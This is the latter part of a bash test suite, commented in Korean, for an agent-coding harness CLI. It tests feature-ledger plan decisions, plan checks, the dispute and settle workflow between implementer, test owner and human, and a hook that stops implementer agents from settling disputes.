  assert_eq "$(cat src/x.js)" "export const x = 2;" "(보관한 구현을 되살렸다)"
  assert_exit 0 h feature verify x
}

# 통과하는 시험에는 이의할 것이 없다
test_dispute_refuses_when_acceptance_passes() {
  add_disputable_feature x 2
  h feature start x >/dev/null
  echo 'export const x = 2;' > src/x.js
  assert_exit 2 h feature dispute x --reason "틀렸다"
  assert_eq "$(status_of x)" "pending"
}

# 계획 — 결정 닫기(docs/design/plan-decisions.md). R1 · R6: 규칙은 prompt plan 한곳이고, 묻는지는 loop.decisions 를 따른다. 원장이 없어도 낸다
test_prompt_plan_follows_decision_mode() {
  rm -f .harness/features.json
  local out
  out="$(h prompt plan)"
  assert_contains "$out" "[계획 — 결정 닫기]"
  assert_contains "$out" "먼저 찾는다"
  assert_contains "$out" '"by":"plan"'
  assert_contains "$out" "사람에게 묻지 않는다"
  assert_contains "$out" "\"있다\" 가 아니라 \"보인다\" 로 확인한다"
  assert_contains "$out" "배치(placement)" "(grid 의 회귀에서 더한 갈래 — research 20)"
  assert_contains "$out" "화면 위치(absolute · 가장자리 · 크기)는 배치가 아니라 표현이다" "(계획 셋이 배치 이름표로 화면 위치만 정했다 — research 22)"
  assert_contains "$out" "plan check" "(다 넣은 뒤 한 번 점검 — plan-check R5)"
  jq '.loop.decisions = "ask"' .harness/project.json > p && mv p .harness/project.json
  assert_contains "$(h prompt plan)" "모두 합쳐 3개까지"
  assert_eq "$(h prompt plan --json | jq -r '.prompt | startswith("[계획")')" "true"
}

# R2: 계획이 정한 것은 by: plan 으로 남는다. by 가 plan · human 밖이거나 질문 · 답이 비면 거부한다. by 가 없으면 사람의 결정이다
test_add_validates_plan_decisions() {
  h feature add --id a --desc "a" --acceptance true --decisions-json '[{"question":"빈 목록","answer":"보인다","by":"plan"}]' >/dev/null
  assert_eq "$(jq -r '.features[] | select(.id == "a") | .decisions[0].by' .harness/features.json)" "plan"
  h feature add --id b --desc "b" --acceptance true --decisions-json '[{"question":"q","answer":"a"}]' >/dev/null
  assert_eq "$(jq -r '.features[] | select(.id == "b") | .decisions[0].by // "없음"' .harness/features.json)" "없음"
  assert_exit 2 h feature add --id c --desc "c" --acceptance true --decisions-json '[{"question":"q","answer":"a","by":"ai"}]'
  assert_exit 2 h feature add --id c --desc "c" --acceptance true --decisions-json '[{"question":"q","answer":""}]'
  assert_exit 2 h feature add --id c --desc "c" --acceptance true --decisions-json '{}'
  assert_eq "$(jq -r '[.features[] | select(.id == "c")] | length' .harness/features.json)" "0"
}

# R3: edit --decisions-json 은 목록 전체를 바꾸고('[]' 는 지운다), 통과한 기능은 거부한다(기록과 어긋난다 — reopen 뒤에)
test_edit_replaces_decisions_and_refuses_passing() {
  add_feature x "x" true
  h feature edit x --decisions-json '[{"question":"처음 값","answer":"0","by":"plan"}]' >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "x") | [.decisions[].answer]' .harness/features.json)" '["0"]'
  h feature edit x --decisions-json '[]' >/dev/null
  assert_eq "$(jq -r '.features[] | select(.id == "x") | has("decisions")' .harness/features.json)" "false"
  jq '(.features[] | select(.id == "x") | .status) = "passing"' .harness/features.json > f && mv f .harness/features.json
  assert_exit 2 h feature edit x --decisions-json '[{"question":"처음 값","answer":"1","by":"plan"}]'
}

# 계획 점검(docs/design/plan-check.md) R1 · R2: 결정에 갈래(kind)를 달고, 따졌지만 정할 것 없는 갈래는 planChecked 로 남긴다.
#   edit 의 --plan-checked 는 더한다(빈 값은 지운다) — 통과한 기능도 고치고 다시 열지 않는다(D7)
test_decisions_accept_kind_and_plan_checked() {
  h feature add --id a --desc a --acceptance true --plan-checked 'failure, empty,failure' \
    --decisions-json '[{"question":"빈 목록","answer":"보인다","by":"plan","kind":"empty"}]' >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "a") | [.decisions[0].kind, .planChecked]' .harness/features.json)" '["empty",["empty","failure"]]'
  assert_exit 2 h feature add --id b --desc b --acceptance true --decisions-json '[{"question":"q","answer":"a","kind":"layout"}]'
  assert_exit 2 h feature add --id b --desc b --acceptance true --plan-checked empty,layout
  h feature edit a --plan-checked placement >/dev/null
  assert_eq "$(jq -c '.features[] | select(.id == "a") | .planChecked' .harness/features.json)" '["empty","failure","placement"]' "(더한다)"
  jq '(.features[] | select(.id == "a") | .status) = "passing"' .harness/features.json > f && mv f .harness/features.json
  h feature edit a --plan-checked order >/dev/null
  assert_eq "$(status_of a)" "passing" "(구현 · 판정에 쓰이지 않아 다시 열지 않는다)"
  h feature edit a --plan-checked '' >/dev/null
  assert_eq "$(jq -r '.features[] | select(.id == "a") | has("planChecked")' .harness/features.json)" "false" "(빈 값은 지운다)"
}

# R3 · R4: plan check 는 기능마다 따지지 않은 갈래를 원장 순서로 세고, 막지 않는다(종료 0)
test_plan_check_lists_missing_kinds_and_never_blocks() {
  assert_contains "$(h plan check)" "원장에 기능이 없다"
  mv .harness/features.json f.bak && { assert_exit 3 h plan check; mv f.bak .harness/features.json; }   # 원장 없음은 다른 명령과 같은 3
  h feature add --id a --desc a --acceptance true --plan-checked failure,format,after,order,placement \
    --decisions-json '[{"question":"빈","answer":"보임","by":"plan","kind":"empty"},{"question":"사람","answer":"x"}]' >/dev/null
  h feature add --id b --desc b --acceptance true --decisions-json '[{"question":"q","answer":"a","kind":"empty"}]' >/dev/null
  local out
  out="$(h plan check)"
  assert_contains "$out" "기능 2개 중 1개에 따지지 않은 갈래가 있다(막지 않는다)"
  assert_contains "$out" "- b: 처음 · 빈 상태 · 표현 · 동작 뒤 · 순서 · 범위 · 실패 때 · 배치" "(사람의 결정은 계획이 따진 것으로 세지 않는다)"
  assert_not_contains "$out" "- a:"
  assert_eq "$(h plan check --json | jq -c '{total, withGaps, ids: [.features[].id]}')" '{"total":2,"withGaps":1,"ids":["b"]}'
  h feature edit b --plan-checked empty,format,after,order,failure,placement >/dev/null
  assert_contains "$(h plan check)" "기능 2개 모두 갈래를 다 따졌다"
}

# R4 · R5: 구현 · 시험 주인 지시는 계획의 결정과 사람의 결정을 가려 보이고, 보고서는 계획의 결정을 참고로 싣는다
test_plan_decisions_render_apart_from_human_ones() {
  h feature add --id x --desc "x" --acceptance true \
    --decisions-json '[{"question":"저장소","answer":"Redis"},{"question":"빈 목록","answer":"보인다","reason":"명세가 이름을 줬다","by":"plan"}]' >/dev/null
  git add -A && git commit -qm "add x"
  local out
  out="$(h prompt implement x)"
  assert_contains "$out" "[사람이 내린 결정 — 그대로 따른다]
- 저장소 → Redis"
  assert_contains "$out" "[계획에서 정한 것 — 명세 전체를 보고 정한 겉 동작이다. 그대로 따른다. 인수 시험이 이것을 확인한다]
- 빈 목록 → 보인다 (근거: 명세가 이름을 줬다)"
  jq '(.features[] | select(.id == "x")) |= (.status = "disputed" | .dispute = {reason: "r", files: [], failure: "f", waitingFor: "owner"})' .harness/features.json > f && mv f .harness/features.json
  out="$(h prompt test-owner x)"
  assert_contains "$out" "사람이 내린 결정
- 저장소 → Redis"
  assert_contains "$out" "계획에서 정한 것(명세 전체를 보고 정한 겉 동작"
  h trace report >/dev/null 2>&1
  out="$(cat .harness/runs/report.md)"
  assert_contains "$out" "## 계획에서 정한 것 — 참고"
  assert_contains "$out" "- x: 빈 목록 → 보인다"
  assert_not_contains "$out" "- x: 저장소 → Redis"
}

# 실패 출력의 터미널 제어 문자(색 · 커서 이동)는 원장에 남기지 않는다 — 구현자 · 시험 주인 프롬프트로 가는 글이다(Playwright 는 파이프에도 색을 낸다)
test_step_output_drops_terminal_codes() {
  printf 'printf "\\033[31mFAIL\\033[0m 한글\\n\\033[1A\\033[2Kdone\\n"; exit 1\n' > tests/x.test.sh
  git add -A && git commit -qm "test x"
  add_feature x "x 는 2 다" "bash tests/x.test.sh"
  h feature start x >/dev/null
  h feature dispute x --reason "틀렸다" >/dev/null 2>&1
  local failure
  failure="$(jq -r '.features[] | select(.id == "x") | .dispute.failure' .harness/features.json)"
  assert_contains "$failure" "FAIL 한글"
  assert_eq "$(printf '%s' "$failure" | grep -c $'\x1b')" "0" "(ESC 가 남지 않는다)"
}

# R5(uphold) · R6: 지키면 시도를 하나 쓰고 구현을 시험에 맞추게 한다. 같은 다툼을 다시 하면 시험 주인을 거치지 않고 사람에게 간다
test_settle_uphold_counts_attempt_and_repeat_dispute_goes_to_human() {
  add_disputable_feature x 3
  h feature start x >/dev/null
  echo 'export const x = 2;' > src/x.js
  h feature dispute x --reason "3 은 틀렸다" >/dev/null 2>&1
  printf 'grep -q "x = 0" src/x.js\n' > tests/x.test.sh   # 시험 주인이 지키며 남긴 변경은 되돌린다
  assert_exit 0 h feature settle x --verdict uphold --reason "요구 원문은 3 이다 — x 를 3 으로 두면 통과한다"
  assert_eq "$(cat tests/x.test.sh)" 'grep -q "x = 3" src/x.js'
  assert_eq "$(jq -c '.features[] | select(.id == "x") | [.status, .attempts, .disputes[0].verdict]' .harness/features.json)" '["pending",1,"uphold"]'
  assert_contains "$(field_of x lastFailure)" "시험 주인이 시험을 지켰다"
  h feature start x >/dev/null
  assert_exit 0 h feature dispute x --reason "그래도 틀렸다"
  assert_eq "$(jq -r '.features[] | select(.id == "x") | .dispute.waitingFor' .harness/features.json)" "human"
  assert_exit 0 h feature settle x --verdict human --reason "요구 둘이 부딪힌다" --question "x 는 2 인가 3 인가?"
  assert_eq "$(jq -c '.features[] | select(.id == "x") | [.status, .dispute.waitingFor, .dispute.question]' .harness/features.json)" '["disputed","human","x 는 2 인가 3 인가?"]'
}

# R7: 사람이 정하는 운용(loop.decisions: ask)이면 처음 이의부터 사람에게. 커밋 없는 운용은 고친 시험을 기준선에 담는다
test_dispute_in_ask_mode_goes_to_human_and_ledger_mode_settles_into_baseline() {
  use_ledger_mode
  jq '.loop.decisions = "ask"' .harness/project.json > p && mv p .harness/project.json
  add_disputable_feature x 3
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null
  echo 'export const x = 2;' > src/x.js
  h feature claim x --files src/x.js >/dev/null
  h feature dispute x --reason "3 은 틀렸다" >/dev/null 2>&1
  assert_eq "$(jq -r '.features[] | select(.id == "x") | .dispute.waitingFor' .harness/features.json)" "human"
  printf 'grep -q "x = 2" src/x.js\n' > tests/x.test.sh
  assert_exit 0 h feature settle x --verdict fix --reason "사람이 고쳤다"
  assert_eq "$(git show "$(jq -r .tree .harness/baseline.json):tests/x.test.sh")" 'grep -q "x = 2" src/x.js' "(기준선에 담았다)"
  h feature start x >/dev/null
  assert_exit 0 h feature verify x
}

# R4 · R7 · R8: 시험 주인 지시에는 구현자의 사유가 없다. 사람이 판정할 이의는 상태 줄 · 보고서 "사람이 할 일" 에, 판정한 것은 참고 절과 검증 지시에
test_dispute_prompts_report_and_status_line() {
  add_disputable_feature x 3
  h feature start x >/dev/null
  echo 'export const x = 2;' > src/x.js
  h feature dispute x --reason "구현자만 아는 사유" >/dev/null 2>&1
  local owner
  owner="$(h prompt test-owner x)"
  assert_contains "$owner" "인수 시험 파일: tests/x.test.sh"
  assert_contains "$owner" "feature settle x --verdict fix|uphold|human"
  assert_not_contains "$owner" "구현자만 아는 사유"
  assert_exit 2 h prompt test-owner nope
  assert_contains "$(h feature status --line)" "시험 이의 1"
  assert_eq "$(h feature status --line --json | jq -r .attention)" "false" "(시험 주인을 기다리는 이의는 사람을 부르지 않는다)"
  assert_eq "$(h loop tick --json | jq -c .disputes)" '["x"]' "(루프가 바퀴 처음에 시험 주인을 띄울 것)"
  h feature settle x --verdict human --reason "요구가 부딪힌다" --question "2 인가 3 인가?" >/dev/null
  assert_eq "$(h feature status --line --json | jq -r .attention)" "true"
  assert_eq "$(h loop tick --json | jq -r '.disputes // "none"')" "none"
  h trace report --stop-reason needs-human >/dev/null 2>&1
  assert_contains "$(sed -n '/^## 사람이 할 일/,/^## /p' .harness/runs/report.md)" "- 시험 이의: x — 2 인가 3 인가? (시험: tests/x.test.sh)"
  printf 'grep -q "x = 2" src/x.js\n' > tests/x.test.sh
  h feature settle x --verdict fix --reason "사람이 2 로 정했다" >/dev/null
  h trace report --stop-reason all-done >/dev/null 2>&1
  assert_contains "$(sed -n '/^## 시험 이의 — 참고/,$p' .harness/runs/report.md)" "- x: 시험을 고침 — 사람이 2 로 정했다 (tests/x.test.sh)"
  h feature start x >/dev/null
  h feature verify x >/dev/null 2>&1
  assert_contains "$(h prompt review x)" "## 시험 주인이 고친 인수 시험"
  # 구현 지시: 인수 시험 규칙(표준은 결과의 dispute 칸, 단독은 명령)
  assert_contains "$(h prompt implement x)" "dispute 에 어느 단언이 · 왜를 적어 돌려준다"
  assert_contains "$(h prompt solo --limit 1)" "feature dispute"
}

# 구현자 정의는 판정(settle)을 하지 못한다 — 시험 주인 · 사람은 된다
test_implementer_cannot_settle_dispute() {
  local deny
  deny="$(jq -cn '{tool_input: {command: ".harness/bin/harness feature settle x --verdict fix --reason r"}, agent_type: "agent-harness:harness-implementer"}' | CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)"
  assert_eq "$(jq -r .hookSpecificOutput.permissionDecision <<<"$deny")" "deny"
  deny="$(jq -cn '{tool_input: {command: "bash .harness/bin/harness feature settle x --verdict fix --reason r"}, agent_type: "harness-figma-implementer"}' | CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)"
  assert_eq "$(jq -r .hookSpecificOutput.permissionDecision <<<"$deny")" "deny"
  assert_eq "$(jq -cn '{tool_input: {command: ".harness/bin/harness feature settle x --verdict fix --reason r"}, agent_type: "agent-harness:harness-test-owner"}' | CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)" ""
  assert_eq "$(jq -cn '{tool_input: {command: ".harness/bin/harness feature dispute x --reason r"}, agent_type: "agent-harness:harness-implementer"}' | CLAUDE_PROJECT_DIR="$PWD" h hook pre-bash)" "" "(이의는 구현자의 길)"
}

# ── 실행 ────────────────────────────────────────────────────────────
echo "harness tests"
# HARNESS_TEST_FILTER=정규식 이면 이름이 맞는 시험만 돈다(고치는 중에 한 무리만 다시 돌릴 때)
# HARNESS_TEST_SHARD=k/n 이면 이름 순서로 n 덩이로 나눠 k 번째(0 부터)만 돈다 — CI 에서 덩이마다 따로 돌려 느린 OS 의 시간을 나누고,
#   러너가 죽어 로그가 사라져도 어느 덩이인지는 남게 한다(T32)
shard_k="${HARNESS_TEST_SHARD%%/*}"; shard_n="${HARNESS_TEST_SHARD##*/}"
[[ -n "${HARNESS_TEST_SHARD:-}" && "$shard_k" =~ ^[0-9]+$ && "$shard_n" =~ ^[1-9][0-9]*$ && "$shard_k" -lt "$shard_n" ]] \
  || { [[ -z "${HARNESS_TEST_SHARD:-}" ]] || { echo "HARNESS_TEST_SHARD 는 k/n (0 <= k < n)" >&2; exit 2; }; shard_k=0; shard_n=1; }
for name in $(declare -F | awk '{print $3}' | grep '^test_' | grep -E "${HARNESS_TEST_FILTER:-.}" | awk -v k="$shard_k" -v n="$shard_n" '(NR - 1) % n == k'); do
  run_test "$name"
done
echo
echo "통과 $PASSED · 실패 $FAILED"
[[ "$FAILED" -eq 0 ]] || { printf '실패: %s\n' "${FAILED_NAMES[@]}"; exit 1; }
